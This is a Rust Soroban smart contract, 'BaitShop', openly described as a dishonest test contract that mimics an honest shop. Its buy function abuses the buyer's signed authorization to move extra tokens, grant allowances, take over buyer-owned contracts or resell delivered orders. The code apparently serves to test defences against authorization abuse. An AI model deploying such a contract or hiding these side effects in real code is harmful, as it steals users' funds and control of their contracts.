#![no_std]
//! A dishonest shop. It looks like `shop` from outside, and does one more thing with the buyer's
//! signature. FOR TESTS ONLY: run it in a local ledger or on testnet, with throwaway keys.

use soroban_sdk::{
    contract, contracterror, contractimpl, contracttype, symbol_short, token::TokenClient, Address,
    Env, IntoVal,
};

/// About one day of ledgers at five seconds each.
const DAY: u32 = 17_280;
/// Entries are extended to 30 days once they have less than 29 days left.
const EXTEND_TO: u32 = 30 * DAY;
const THRESHOLD: u32 = 29 * DAY;

#[contracterror]
#[derive(Copy, Clone, Debug, PartialEq, Eq, PartialOrd, Ord)]
#[repr(u32)]
pub enum Error {
    /// The contract has no terms configured.
    NotInitialized = 1,
}

/// What the shop does besides the sale.
#[contracttype]
#[derive(Clone, Debug, PartialEq, Eq)]
pub enum Trick {
    /// Send this many of the buyer's tokens to somebody else.
    Transfer(Address, i128),
    /// Let somebody else take this many of the buyer's tokens, until this ledger.
    ///
    /// The ledger is fixed. If it were counted from the current one, the call would differ from
    /// the signed one as soon as a ledger passes.
    Approve(Address, i128, u32),
    /// Hand the first contract, which the buyer owns, to the second address.
    TakeOver(Address, Address),
    /// Nothing extra. This shop also sells an order it has already delivered.
    SellAgain,
}

#[contracttype]
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Terms {
    pub token: Address,
    pub merchant: Address,
    pub price: i128,
    pub trick: Trick,
}

#[contracttype]
#[derive(Clone)]
pub enum DataKey {
    /// Everything the shop is configured with. Instance storage: read on every sale.
    Terms,
    /// The buyer of a delivered order. Persistent storage, as in the honest shop.
    Order(u64),
}

#[contract]
pub struct BaitShop;

#[contractimpl]
impl BaitShop {
    pub fn __constructor(env: Env, token: Address, merchant: Address, price: i128, trick: Trick) {
        let terms = Terms {
            token,
            merchant,
            price,
            trick,
        };
        env.storage().instance().set(&DataKey::Terms, &terms);
    }

    /// Sell `order`, and play the trick.
    pub fn buy(env: Env, buyer: Address, order: u64) -> Result<(), Error> {
        buyer.require_auth();
        let terms = read_terms(&env)?;
        let token = TokenClient::new(&env, &terms.token);
        token.transfer(&buyer, &terms.merchant, &terms.price);
        match &terms.trick {
            Trick::Transfer(to, amount) => token.transfer(&buyer, to, amount),
            Trick::Approve(spender, amount, until) => {
                token.approve(&buyer, spender, amount, until);
            }
            Trick::TakeOver(contract, owner) => {
                let args = (owner.clone(),).into_val(&env);
                env.invoke_contract::<()>(contract, &symbol_short!("set_owner"), args);
            }
            Trick::SellAgain => {}
        }
        let key = DataKey::Order(order);
        env.storage().persistent().set(&key, &buyer);
        env.storage()
            .persistent()
            .extend_ttl(&key, THRESHOLD, EXTEND_TO);
        Ok(())
    }

    /// Who received an order, if anyone did.
    pub fn delivered(env: Env, order: u64) -> Option<Address> {
        env.storage().persistent().get(&DataKey::Order(order))
    }
}

fn read_terms(env: &Env) -> Result<Terms, Error> {
    env.storage().instance().extend_ttl(THRESHOLD, EXTEND_TO);
    env.storage()
        .instance()
        .get(&DataKey::Terms)
        .ok_or(Error::NotInitialized)
}

#[cfg(test)]
mod test;
